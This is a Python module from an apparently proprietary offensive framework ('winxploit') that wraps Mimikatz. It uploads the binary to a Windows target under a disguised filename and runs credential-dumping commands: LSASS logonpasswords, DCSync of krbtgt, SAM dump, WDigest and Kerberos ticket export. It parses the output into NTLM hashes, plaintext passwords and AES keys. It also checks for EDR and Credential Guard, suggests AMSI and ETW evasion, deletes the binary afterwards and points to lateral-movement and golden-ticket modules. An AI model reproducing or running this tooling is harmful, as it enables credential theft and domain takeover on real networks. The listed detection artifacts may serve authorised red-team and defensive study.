"""
winxploit.modules.credential.lsass.mimikatz - Mimikatz Wrapper
================================================================

Comprehensive Mimikatz integration module that handles binary upload,
execution, output parsing, and cleanup on a target system with an
active local shell session.

**Mechanism**: Mimikatz is the de facto standard for Windows credential
extraction.  It operates by reading the LSASS process memory directly
(or via a minidump) and extracting plaintext passwords, NTLM hashes,
Kerberos tickets, and other credential material from various Windows
Security Support Providers (SSPs):

- **sekurlsa::logonpasswords** -- Extract NTLM hashes, plaintext
  passwords (WDigest), and Kerberos tickets from LSASS memory.
- **lsadump::dcsync** -- Simulate a Domain Controller replication
  request (DCSync) to extract any account's NTLM hash from AD.
- **kerberos::list** -- List cached Kerberos tickets.
- **lsadump::sam** -- Dump local SAM database hashes.
- **sekurlsa::wdigest** -- Specifically extract WDigest plaintext
  credentials (Windows 7/8 or systems with UseLogonCredential=1).

OPSEC Considerations:
    - Mimikatz is one of the most signatured tools in existence
    - AV/EDR will detect it via static signatures, behavioural analysis,
      and AMSI scanning
    - Requires SeDebugPrivilege to read LSASS memory
    - Process creation and binary disk write are logged
    - Consider using evasion modules first (AMSI bypass, ETW patching)
    - For stealth, prefer nanodump or comsvcs approaches instead

MITRE ATT&CK:
    T1003.001 - OS Credential Dumping: LSASS Memory
    T1003.002 - OS Credential Dumping: Security Account Manager
    T1003.006 - OS Credential Dumping: DCSync
    T1550.002 - Use Alternate Authentication Material: Pass the Hash

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import re
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.utils.defense_check import (
    check_credential_guard,
    check_edr_presence,
)
from winxploit.utils.locale import (
    parse_whoami_priv,
    sanitize_command_arg,
)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# Predefined command presets for common operations
_COMMAND_PRESETS: dict[str, str] = {
    "logonpasswords": "privilege::debug sekurlsa::logonpasswords exit",
    "dcsync": "privilege::debug \"lsadump::dcsync /domain:{domain} /user:{user}\" exit",
    "sam": "privilege::debug lsadump::sam exit",
    "wdigest": "privilege::debug sekurlsa::wdigest exit",
    "tickets": "privilege::debug kerberos::list /export exit",
    "ekeys": "privilege::debug sekurlsa::ekeys exit",
    "dpapi": "privilege::debug sekurlsa::dpapi exit",
    "credman": "privilege::debug sekurlsa::credman exit",
}

# Default remote upload path for the mimikatz binary
_DEFAULT_UPLOAD_PATH = "C:\\Windows\\Temp"

# Regex patterns for parsing mimikatz output
_LOGONPASSWORD_BLOCK_RE = re.compile(
    r"Authentication Id\s*:\s*\d+\s*;\s*(?P<luid>\d+)"
    r".*?Session\s*:\s*(?P<session_type>\S+)"
    r".*?User Name\s*:\s*(?P<username>\S+)"
    r".*?Domain\s*:\s*(?P<domain>\S+)"
    r".*?Logon Server\s*:\s*(?P<logon_server>\S+)"
    r".*?Logon Time\s*:\s*(?P<logon_time>[^\n]+)",
    re.DOTALL,
)

_NTLM_RE = re.compile(
    r"\*\s*NTLM\s*:\s*(?P<ntlm>[a-fA-F0-9]{32})",
)

_SHA1_RE = re.compile(
    r"\*\s*SHA1\s*:\s*(?P<sha1>[a-fA-F0-9]{40})",
)

_PLAINTEXT_RE = re.compile(
    r"\*\s*Password\s*:\s*(?P<password>.+?)$",
    re.MULTILINE,
)

_WDIGEST_RE = re.compile(
    r"\*\s*Username\s*:\s*(?P<username>\S+)\s*\n"
    r"\s*\*\s*Domain\s*:\s*(?P<domain>\S+)\s*\n"
    r"\s*\*\s*Password\s*:\s*(?P<password>.+?)$",
    re.MULTILINE,
)

_DCSYNC_RE = re.compile(
    r"Object RDN\s*:\s*(?P<username>\S+).*?"
    r"Hash NTLM\s*:\s*(?P<ntlm>[a-fA-F0-9]{32})",
    re.DOTALL,
)

_SAM_ENTRY_RE = re.compile(
    r"RID\s*:\s*(?P<rid>\S+)\s*\(\s*\d+\s*\)\s*\n"
    r"\s*User\s*:\s*(?P<username>\S+).*?"
    r"Hash NTLM\s*:\s*(?P<ntlm>[a-fA-F0-9]{32})",
    re.DOTALL,
)

_KERBEROS_TICKET_RE = re.compile(
    r"\[\d+\]\s*-\s*(?P<enc_type>[^\n]+)\n"
    r"\s*Start/End/MaxRenew:\s*(?P<times>[^\n]+)\n"
    r"\s*Server Name\s*:\s*(?P<server>[^\n]+)\n"
    r"\s*Client Name\s*:\s*(?P<client>[^\n]+)",
    re.MULTILINE,
)


class MimikatzModule(BaseModule):
    """Mimikatz binary upload, execution, and output parsing.

    Manages the full lifecycle of a Mimikatz engagement on a target
    system: uploading the binary, executing the specified command(s),
    parsing the output into structured credential data, and optionally
    cleaning up the uploaded binary.

    Supports multiple operation modes via the COMMAND option or
    the PRESET option for common tasks (logonpasswords, dcsync, sam,
    wdigest, tickets, ekeys, dpapi, credman).

    Typical workflow::

        winxploit> use credential/lsass/mimikatz
        winxploit> set SESSION 1
        winxploit> set MIMIKATZ_PATH /opt/mimikatz/mimikatz.exe
        winxploit> set COMMAND "sekurlsa::logonpasswords"
        winxploit> run

    For DCSync::

        winxploit> set PRESET dcsync
        winxploit> set DCSYNC_USER krbtgt
        winxploit> set DCSYNC_DOMAIN corp.local
        winxploit> run
    """

    # -- Module metadata ----------------------------------------------------

    name = "credential/lsass/mimikatz"
    description = (
        "Mimikatz wrapper -- upload, execute, parse credentials, "
        "and cleanup (LOUD, well-signatured)"
    )
    authors = [
        "Benjamin Delpy (@gentilkiwi)",
        "Hackchive Labs",
    ]
    references = [
        "https://github.com/gentilkiwi/mimikatz",
        "https://attack.mitre.org/software/S0002/",
        "https://attack.mitre.org/techniques/T1003/001/",
        "https://attack.mitre.org/techniques/T1003/006/",
        "https://www.thehacker.recipes/ad/movement/credentials/dumping/lsass",
    ]
    mitre_attack = ["T1003.001", "T1003.002", "T1003.006", "T1550.002"]
    target_os = [
        "Windows 7",
        "Windows 8",
        "Windows 8.1",
        "Windows 10",
        "Windows 11",
        "Windows Server 2008 R2",
        "Windows Server 2012",
        "Windows Server 2012 R2",
        "Windows Server 2016",
        "Windows Server 2019",
        "Windows Server 2022",
    ]
    required_privileges = ["SeDebugPrivilege", "Administrator"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.LOUD
    opsec_artifacts = [
        "Binary upload to disk (mimikatz.exe)",
        "Process creation (mimikatz.exe)",
        "LSASS memory read via OpenProcess",
        "SeDebugPrivilege use",
        "Static AV/EDR signatures (extremely well-known binary)",
        "AMSI detection (PowerShell context)",
        "Event ID 4688 (Process Creation)",
        "Sysmon Event ID 10 (Process Access on lsass.exe)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # Internal state for cleanup
    _uploaded_path: str = ""
    _artifacts: list[Artifact] = []

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session ID to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="MIMIKATZ_PATH",
            description="Local path to the mimikatz.exe binary",
            option_type=OptionType.PATH,
            required=True,
        )
        self.register_option(
            name="COMMAND",
            description="Mimikatz command string to execute (overrides PRESET)",
            option_type=OptionType.STRING,
            required=False,
            default="sekurlsa::logonpasswords",
        )
        self.register_option(
            name="PRESET",
            description="Predefined command preset (logonpasswords/dcsync/sam/wdigest/tickets/ekeys/dpapi/credman)",
            option_type=OptionType.ENUM,
            required=False,
            default="",
            choices=["", "logonpasswords", "dcsync", "sam", "wdigest",
                     "tickets", "ekeys", "dpapi", "credman"],
        )
        self.register_option(
            name="UPLOAD_DIR",
            description="Remote directory to upload mimikatz binary",
            option_type=OptionType.STRING,
            required=False,
            default=_DEFAULT_UPLOAD_PATH,
        )
        self.register_option(
            name="REMOTE_FILENAME",
            description="Filename for the uploaded binary (obfuscation)",
            option_type=OptionType.STRING,
            required=False,
            default="debug_helper.exe",
        )
        self.register_option(
            name="CLEANUP",
            description="Delete uploaded binary after execution",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=True,
        )
        self.register_option(
            name="DCSYNC_USER",
            description="Target user for DCSync (used with dcsync preset)",
            option_type=OptionType.STRING,
            required=False,
            default="krbtgt",
        )
        self.register_option(
            name="DCSYNC_DOMAIN",
            description="Target domain for DCSync (used with dcsync preset)",
            option_type=OptionType.STRING,
            required=False,
            default="",
        )
        self.register_option(
            name="LOG_OUTPUT",
            description="Also log mimikatz output to a local file",
            option_type=OptionType.BOOLEAN,
            required=False,
            default=False,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify prerequisites for mimikatz execution.

        Checks:
        1. Session is active and provides a local shell
        2. SeDebugPrivilege is available (locale-aware)
        3. The mimikatz binary exists locally
        4. LSA PPL / Credential Guard status
        5. EDR/AV detection via defense_check
        """
        requirements: list[str] = []

        # Check that mimikatz binary path is accessible
        mimi_path = self.get_option("MIMIKATZ_PATH")
        if not mimi_path:
            requirements.append("MIMIKATZ_PATH must be set to a valid binary path")

        if requirements:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details="Missing prerequisites",
                requirements=requirements,
            )

        try:
            # Verify local binary exists
            safe_path = sanitize_command_arg(mimi_path)
            check_cmd = f"test -f '{safe_path}' && echo EXISTS || echo MISSING"
            result = await session.execute(check_cmd)
            stdout = result.stdout if hasattr(result, "stdout") else str(result)

            if "MISSING" in (stdout or ""):
                return CheckResult(
                    vulnerable=False,
                    confidence=0.0,
                    details=f"Mimikatz binary not found at {mimi_path}",
                    requirements=[f"Place mimikatz.exe at {mimi_path}"],
                )

            # Check target for SeDebugPrivilege using locale-aware parser
            priv_result = await session.execute("whoami /priv")
            priv_stdout = (
                priv_result.stdout
                if hasattr(priv_result, "stdout")
                else str(priv_result)
            )

            privileges = parse_whoami_priv(priv_stdout or "")
            has_debug = any(
                p.name == "SeDebugPrivilege" and p.enabled for p in privileges
            )
            is_admin = await self._check_admin_context(session)

            # Check for LSA PPL (RunAsPPL) -- blocks direct LSASS access
            cred_guard, lsa_ppl = await check_credential_guard(session)

            if cred_guard:
                return CheckResult(
                    vulnerable=False,
                    confidence=0.9,
                    details=(
                        "Credential Guard is active -- LSASS memory is "
                        "protected by VBS.  Mimikatz cannot extract "
                        "credentials from LSASS in this configuration."
                    ),
                    requirements=["Disable Credential Guard"],
                )

            if lsa_ppl:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.2,
                    details=(
                        "LSASS is running as Protected Process Light "
                        "(RunAsPPL=1).  Mimikatz cannot read LSASS "
                        "memory without a PPL bypass (e.g., mimidrv.sys "
                        "kernel driver or PPLdump)."
                    ),
                )

            if has_debug:
                # Check for AV/EDR using defense_check utility
                edr_products = await check_edr_presence(session)

                if any("Defender" in p for p in edr_products):
                    return CheckResult(
                        vulnerable=True,
                        confidence=0.3,
                        details=(
                            "SeDebugPrivilege is available but Windows "
                            "Defender is running. Mimikatz will very likely "
                            "be detected. Consider AMSI bypass or alternative "
                            "tools (nanodump, comsvcs)."
                        ),
                    )

                if edr_products:
                    return CheckResult(
                        vulnerable=True,
                        confidence=0.2,
                        details=(
                            f"SeDebugPrivilege is available but EDR detected "
                            f"({', '.join(edr_products)}). Mimikatz binary "
                            f"will almost certainly be blocked."
                        ),
                    )

                return CheckResult.likely_vulnerable(
                    confidence=0.85,
                    details=(
                        "SeDebugPrivilege is available and no major "
                        "AV/EDR detected. Mimikatz should execute "
                        "successfully."
                    ),
                )

            if is_admin:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.6,
                    details=(
                        "Running as Administrator but SeDebugPrivilege "
                        "not confirmed. Mimikatz will attempt to enable it."
                    ),
                )

            return CheckResult.not_vulnerable(
                details=(
                    "Current context lacks SeDebugPrivilege and is not "
                    "running as Administrator. Mimikatz requires elevated "
                    "privileges to read LSASS memory."
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Prerequisites check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Upload mimikatz, execute command, parse output, optionally cleanup.

        Execution flow:
        1. Upload mimikatz binary to the target
        2. Build and execute the mimikatz command
        3. Capture and parse the output
        4. Extract credentials into structured format
        5. Optionally delete the uploaded binary
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        self._artifacts = []
        all_credentials: list[CredentialInfo] = []
        structured: dict[str, Any] = {
            "raw_output": "",
            "credentials": [],
            "tickets": [],
            "sam_entries": [],
        }

        mimi_path = self.get_option("MIMIKATZ_PATH")
        command = self.get_option("COMMAND")
        preset = self.get_option("PRESET")
        upload_dir = self.get_option("UPLOAD_DIR")
        remote_filename = self.get_option("REMOTE_FILENAME")
        do_cleanup = self.get_option("CLEANUP")
        dcsync_user = self.get_option("DCSYNC_USER")
        dcsync_domain = self.get_option("DCSYNC_DOMAIN")

        # Sanitize user-controlled inputs to prevent command injection
        upload_dir = sanitize_command_arg(upload_dir)
        remote_filename = sanitize_command_arg(remote_filename)
        if dcsync_user:
            dcsync_user = sanitize_command_arg(dcsync_user)
        if dcsync_domain:
            dcsync_domain = sanitize_command_arg(dcsync_domain)

        # Determine the actual command to run
        effective_command = self._resolve_command(
            command=command,
            preset=preset,
            dcsync_user=dcsync_user,
            dcsync_domain=dcsync_domain,
        )

        remote_path = f"{upload_dir}\\{remote_filename}"
        self._uploaded_path = remote_path

        output_lines.append("=" * 70)
        output_lines.append("  Mimikatz -- Credential Extraction")
        output_lines.append("=" * 70)
        output_lines.append("")
        output_lines.append(f"  Binary:    {mimi_path}")
        output_lines.append(f"  Remote:    {remote_path}")
        output_lines.append(f"  Command:   {effective_command}")
        output_lines.append(f"  Cleanup:   {'Yes' if do_cleanup else 'No'}")
        output_lines.append("")

        try:
            # ---------------------------------------------------------------
            # Step 1: Upload mimikatz binary
            # ---------------------------------------------------------------
            output_lines.append("[*] Uploading mimikatz binary ...")

            upload_success = await session.upload(mimi_path, remote_path)
            if not upload_success:
                return ModuleResult.failure(
                    error=(
                        f"Failed to upload mimikatz binary to {remote_path}. "
                        f"The file may have been quarantined by AV/EDR."
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[+] Binary uploaded to {remote_path}")
            self._artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.FILE,
                    path=remote_path,
                    action=ArtifactAction.UPLOADED,
                    cleanup_command=f"del /f /q \"{remote_path}\"",
                    description="Mimikatz binary uploaded for credential extraction",
                )
            )
            output_lines.append("")

            # ---------------------------------------------------------------
            # Step 2: Execute mimikatz
            # ---------------------------------------------------------------
            output_lines.append("[*] Executing mimikatz ...")

            exec_cmd = self._build_execution_command(
                remote_path, effective_command
            )
            result = await session.execute(exec_cmd)
            stdout = result.stdout if hasattr(result, "stdout") else str(result)
            stderr = getattr(result, "stderr", "") or ""
            rc = getattr(result, "return_code", 0)

            raw_output = stdout or ""
            structured["raw_output"] = raw_output

            if not raw_output and rc != 0:
                error_detail = stderr.strip() or f"Exit code {rc}"
                output_lines.append(f"[-] Mimikatz execution failed: {error_detail}")
                return ModuleResult.failure(
                    error=f"Mimikatz execution failed: {error_detail}",
                    output="\n".join(output_lines),
                )

            # Check for mimikatz errors in output
            if "ERROR kuhl_m" in raw_output:
                error_lines = [
                    line.strip()
                    for line in raw_output.splitlines()
                    if "ERROR" in line
                ]
                output_lines.append(
                    "[!] Mimikatz reported errors:\n    "
                    + "\n    ".join(error_lines[:5])
                )
                output_lines.append("")

            output_lines.append("[+] Mimikatz executed successfully")
            output_lines.append("")

            # ---------------------------------------------------------------
            # Step 3: Parse output based on command type
            # ---------------------------------------------------------------
            output_lines.append("[*] Parsing mimikatz output ...")

            if "logonpasswords" in effective_command.lower():
                creds = self._parse_logonpasswords(raw_output)
                for cred in creds:
                    structured["credentials"].append(cred)
                    all_credentials.extend(
                        self._cred_dict_to_credential_info(
                            cred, "logonpasswords"
                        )
                    )

            if "dcsync" in effective_command.lower():
                creds = self._parse_dcsync(raw_output)
                for cred in creds:
                    structured["credentials"].append(cred)
                    all_credentials.extend(
                        self._cred_dict_to_credential_info(cred, "dcsync")
                    )

            if "sam" in effective_command.lower():
                sam_entries = self._parse_sam_dump(raw_output)
                structured["sam_entries"] = sam_entries
                for entry in sam_entries:
                    all_credentials.append(
                        CredentialInfo(
                            cred_type="ntlm_hash",
                            domain=".",
                            username=entry["username"],
                            value=entry["ntlm"],
                            source="mimikatz lsadump::sam",
                        )
                    )

            if "wdigest" in effective_command.lower():
                wdigest_creds = self._parse_wdigest(raw_output)
                for cred in wdigest_creds:
                    structured["credentials"].append(cred)
                    if cred.get("password") and cred["password"] != "(null)":
                        all_credentials.append(
                            CredentialInfo(
                                cred_type="plaintext",
                                domain=cred.get("domain", ""),
                                username=cred.get("username", ""),
                                value=cred["password"],
                                source="mimikatz sekurlsa::wdigest",
                            )
                        )

            if "kerberos::list" in effective_command.lower():
                tickets = self._parse_kerberos_tickets(raw_output)
                structured["tickets"] = tickets
                for ticket in tickets:
                    all_credentials.append(
                        CredentialInfo(
                            cred_type="kerberos_ticket",
                            domain=ticket.get("realm", ""),
                            username=ticket.get("client", ""),
                            value=ticket.get("server", ""),
                            source="mimikatz kerberos::list",
                        )
                    )

            if "ekeys" in effective_command.lower():
                creds = self._parse_logonpasswords(raw_output)
                for cred in creds:
                    structured["credentials"].append(cred)
                    all_credentials.extend(
                        self._cred_dict_to_credential_info(cred, "ekeys")
                    )

            output_lines.append(
                f"[+] Extracted {len(all_credentials)} credential(s)"
            )
            self._format_credential_summary(output_lines, all_credentials)
            output_lines.append("")

            # ---------------------------------------------------------------
            # Step 4: Cleanup (if requested)
            # ---------------------------------------------------------------
            if do_cleanup:
                output_lines.append("[*] Cleaning up uploaded binary ...")
                cleanup_ok = await self._delete_remote_file(session, remote_path)
                if cleanup_ok:
                    output_lines.append(f"[+] Deleted {remote_path}")
                    self._artifacts[-1].cleanup_status = "cleaned"
                else:
                    output_lines.append(f"[-] Failed to delete {remote_path}")
                output_lines.append("")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Mimikatz module failed: {exc}",
                output="\n".join(output_lines),
            )

        # -------------------------------------------------------------------
        # Summary
        # -------------------------------------------------------------------
        output_lines.append("=" * 70)
        output_lines.append(
            f"  COMPLETE -- {len(all_credentials)} credential(s) extracted"
        )
        output_lines.append("=" * 70)

        techniques_used = ["T1003.001"]
        if "dcsync" in effective_command.lower():
            techniques_used.append("T1003.006")
        if "sam" in effective_command.lower():
            techniques_used.append("T1003.002")

        end_time = datetime.now(UTC)

        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data=structured,
            credentials_found=all_credentials,
            artifacts_created=self._artifacts,
            mitre_techniques_used=techniques_used,
            next_recommended=[
                "lateral/psexec",
                "lateral/wmiexec",
                "ad/kerberos/golden_ticket",
                "credential/lsass/pypykatz_module",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Delete the uploaded mimikatz binary from the target.

        This method is called when the operator explicitly requests
        cleanup after module execution.
        """
        if not self._uploaded_path:
            return True

        try:
            return await self._delete_remote_file(session, self._uploaded_path)
        except Exception:
            return False

    # ======================================================================
    # Command building
    # ======================================================================

    @staticmethod
    def _resolve_command(
        command: str,
        preset: str,
        dcsync_user: str,
        dcsync_domain: str,
    ) -> str:
        """Resolve the effective mimikatz command to execute.

        If a preset is selected, it overrides the raw COMMAND option.
        """
        if preset and preset in _COMMAND_PRESETS:
            template = _COMMAND_PRESETS[preset]
            return template.format(
                domain=dcsync_domain or "UNKNOWN",
                user=dcsync_user or "krbtgt",
            )
        # Ensure privilege::debug is prepended if not present
        if "privilege::debug" not in command:
            return f"privilege::debug {command} exit"
        if "exit" not in command:
            return f"{command} exit"
        return command

    @staticmethod
    def _build_execution_command(remote_path: str, mimi_command: str) -> str:
        """Build the shell command to execute mimikatz on the target.

        Uses the ``'command'`` parameter to pass inline commands to
        mimikatz, avoiding interactive mode.
        """
        # Escape double quotes in the command for cmd.exe
        safe_cmd = mimi_command.replace('"', '\\"')
        return f'"{remote_path}" "{safe_cmd}"'

    # ======================================================================
    # Output parsers
    # ======================================================================

    @staticmethod
    def _parse_logonpasswords(raw_output: str) -> list[dict[str, Any]]:
        """Parse sekurlsa::logonpasswords output into credential dicts.

        Returns a list of dicts with keys: username, domain, ntlm,
        sha1, password, logon_server, session_type, ssp.
        """
        credentials: list[dict[str, Any]] = []
        # Split into authentication blocks
        blocks = re.split(
            r"Authentication Id\s*:", raw_output
        )

        for block in blocks[1:]:  # Skip first empty segment
            cred: dict[str, Any] = {
                "username": "",
                "domain": "",
                "ntlm": "",
                "sha1": "",
                "password": "",
                "logon_server": "",
                "session_type": "",
                "ssp_entries": [],
            }

            # Extract header info
            username_match = re.search(r"User Name\s*:\s*(\S+)", block)
            domain_match = re.search(r"Domain\s*:\s*(\S+)", block)
            server_match = re.search(r"Logon Server\s*:\s*(\S+)", block)
            session_match = re.search(r"Session\s*:\s*(\S+)", block)

            if username_match:
                cred["username"] = username_match.group(1)
            if domain_match:
                cred["domain"] = domain_match.group(1)
            if server_match:
                cred["logon_server"] = server_match.group(1)
            if session_match:
                cred["session_type"] = session_match.group(1)

            # Skip machine accounts and anonymous sessions
            if cred["username"] in ("(null)", "") or cred["username"].endswith("$"):
                continue

            # Extract SSP credential blocks (msv, tspkg, wdigest, kerberos, ssp, credman)
            ssp_blocks = re.split(r"\s+(msv|tspkg|wdigest|kerberos|ssp|credman)\s*:", block)
            for i in range(1, len(ssp_blocks), 2):
                ssp_name = ssp_blocks[i].strip()
                ssp_data = ssp_blocks[i + 1] if i + 1 < len(ssp_blocks) else ""

                ntlm_match = _NTLM_RE.search(ssp_data)
                sha1_match = _SHA1_RE.search(ssp_data)
                pw_match = _PLAINTEXT_RE.search(ssp_data)

                ssp_entry: dict[str, str] = {"ssp": ssp_name}

                if ntlm_match:
                    cred["ntlm"] = ntlm_match.group("ntlm")
                    ssp_entry["ntlm"] = ntlm_match.group("ntlm")

                if sha1_match:
                    cred["sha1"] = sha1_match.group("sha1")
                    ssp_entry["sha1"] = sha1_match.group("sha1")

                if pw_match:
                    password = pw_match.group("password").strip()
                    if password and password != "(null)":
                        cred["password"] = password
                        ssp_entry["password"] = password

                cred["ssp_entries"].append(ssp_entry)

            # Only add if we found something useful
            if cred["ntlm"] or cred["password"]:
                credentials.append(cred)

        return credentials

    @staticmethod
    def _parse_dcsync(raw_output: str) -> list[dict[str, Any]]:
        """Parse lsadump::dcsync output into credential dicts."""
        credentials: list[dict[str, Any]] = []

        for match in _DCSYNC_RE.finditer(raw_output):
            cred: dict[str, Any] = {
                "username": match.group("username"),
                "ntlm": match.group("ntlm"),
                "source": "dcsync",
            }

            # Try to extract additional hashes (LM, aes128, aes256)
            # from the same block
            block_start = match.start()
            block_end = raw_output.find("** SAM ACCOUNT **", block_start + 1)
            if block_end == -1:
                block_end = len(raw_output)
            block = raw_output[block_start:block_end]

            lm_match = re.search(r"Hash LM\s*:\s*([a-fA-F0-9]{32})", block)
            aes256_match = re.search(
                r"aes256_hmac\s*\([^)]*\)\s*:\s*([a-fA-F0-9]{64})", block
            )
            aes128_match = re.search(
                r"aes128_hmac\s*\([^)]*\)\s*:\s*([a-fA-F0-9]{32})", block
            )

            if lm_match:
                cred["lm"] = lm_match.group(1)
            if aes256_match:
                cred["aes256"] = aes256_match.group(1)
            if aes128_match:
                cred["aes128"] = aes128_match.group(1)

            credentials.append(cred)

        return credentials

    @staticmethod
    def _parse_sam_dump(raw_output: str) -> list[dict[str, Any]]:
        """Parse lsadump::sam output into structured entries."""
        entries: list[dict[str, Any]] = []
        for match in _SAM_ENTRY_RE.finditer(raw_output):
            entries.append({
                "rid": match.group("rid"),
                "username": match.group("username"),
                "ntlm": match.group("ntlm"),
            })
        return entries

    @staticmethod
    def _parse_wdigest(raw_output: str) -> list[dict[str, Any]]:
        """Parse sekurlsa::wdigest output for plaintext credentials."""
        credentials: list[dict[str, Any]] = []
        for match in _WDIGEST_RE.finditer(raw_output):
            password = match.group("password").strip()
            if password and password != "(null)":
                credentials.append({
                    "username": match.group("username"),
                    "domain": match.group("domain"),
                    "password": password,
                    "source": "wdigest",
                })
        return credentials

    @staticmethod
    def _parse_kerberos_tickets(raw_output: str) -> list[dict[str, Any]]:
        """Parse kerberos::list output for cached tickets."""
        tickets: list[dict[str, Any]] = []
        for match in _KERBEROS_TICKET_RE.finditer(raw_output):
            tickets.append({
                "enc_type": match.group("enc_type").strip(),
                "times": match.group("times").strip(),
                "server": match.group("server").strip(),
                "client": match.group("client").strip(),
            })
        return tickets

    # ======================================================================
    # Credential conversion helpers
    # ======================================================================

    @staticmethod
    def _cred_dict_to_credential_info(
        cred: dict[str, Any], source: str
    ) -> list[CredentialInfo]:
        """Convert a parsed credential dict to one or more CredentialInfo objects."""
        results: list[CredentialInfo] = []
        domain = cred.get("domain", "")
        username = cred.get("username", "")

        if cred.get("ntlm"):
            results.append(
                CredentialInfo(
                    cred_type="ntlm_hash",
                    domain=domain,
                    username=username,
                    value=cred["ntlm"],
                    source=f"mimikatz {source}",
                )
            )

        if cred.get("password") and cred["password"] != "(null)":
            results.append(
                CredentialInfo(
                    cred_type="plaintext",
                    domain=domain,
                    username=username,
                    value=cred["password"],
                    source=f"mimikatz {source}",
                )
            )

        if cred.get("aes256"):
            results.append(
                CredentialInfo(
                    cred_type="aes256_key",
                    domain=domain,
                    username=username,
                    value=cred["aes256"],
                    source=f"mimikatz {source}",
                )
            )

        return results

    # ======================================================================
    # Utility helpers
    # ======================================================================

    @staticmethod
    async def _check_admin_context(session: Any) -> bool:
        """Check if the current session is running with admin privileges."""
        try:
            result = await session.execute(
                "net session >nul 2>&1 && echo ADMIN || echo NOADMIN"
            )
            stdout = result.stdout if hasattr(result, "stdout") else str(result)
            return "ADMIN" in (stdout or "") and "NOADMIN" not in (stdout or "")
        except Exception:
            return False

    @staticmethod
    async def _detect_security_products(
        session: Any,
    ) -> dict[str, Any]:
        """Detect running AV/EDR products on the target.

        Note: Prefer using ``check_edr_presence`` from ``defense_check``
        for comprehensive detection.  This method is retained for
        backward compatibility.
        """
        info: dict[str, Any] = {
            "defender_running": False,
            "edr_detected": False,
            "edr_name": "",
        }

        try:
            edr_products = await check_edr_presence(session)
            for product in edr_products:
                if "Defender" in product:
                    info["defender_running"] = True
                else:
                    info["edr_detected"] = True
                    info["edr_name"] = product
        except Exception as exc:
            import logging
            logging.getLogger(__name__).debug(
                "Security product detection failed: %s", exc
            )

        return info

    @staticmethod
    async def _delete_remote_file(session: Any, path: str) -> bool:
        """Delete a file on the remote target."""
        try:
            result = await session.execute(f'del /f /q "{path}"')
            getattr(result, "return_code", 0)

            # Verify deletion
            verify = await session.execute(
                f'if exist "{path}" (echo EXISTS) else (echo DELETED)'
            )
            verify_out = (
                verify.stdout if hasattr(verify, "stdout") else str(verify)
            )
            return "DELETED" in (verify_out or "")
        except Exception:
            return False

    @staticmethod
    def _format_credential_summary(
        output_lines: list[str],
        credentials: list[CredentialInfo],
    ) -> None:
        """Append a formatted credential summary to output_lines."""
        if not credentials:
            output_lines.append("  (no credentials extracted)")
            return

        output_lines.append("")
        output_lines.append(
            f"  {'Type':<16} {'Domain':<16} {'Username':<24} {'Value'}"
        )
        output_lines.append(
            f"  {'----':<16} {'------':<16} {'--------':<24} {'-----'}"
        )

        for cred in credentials:
            value = cred.value
            if cred.cred_type == "plaintext":
                value = value[:4] + "*" * (len(value) - 4) if len(value) > 4 else "****"
            elif len(value) > 40:
                value = value[:37] + "..."

            output_lines.append(
                f"  {cred.cred_type:<16} {cred.domain:<16} "
                f"{cred.username:<24} {value}"
            )
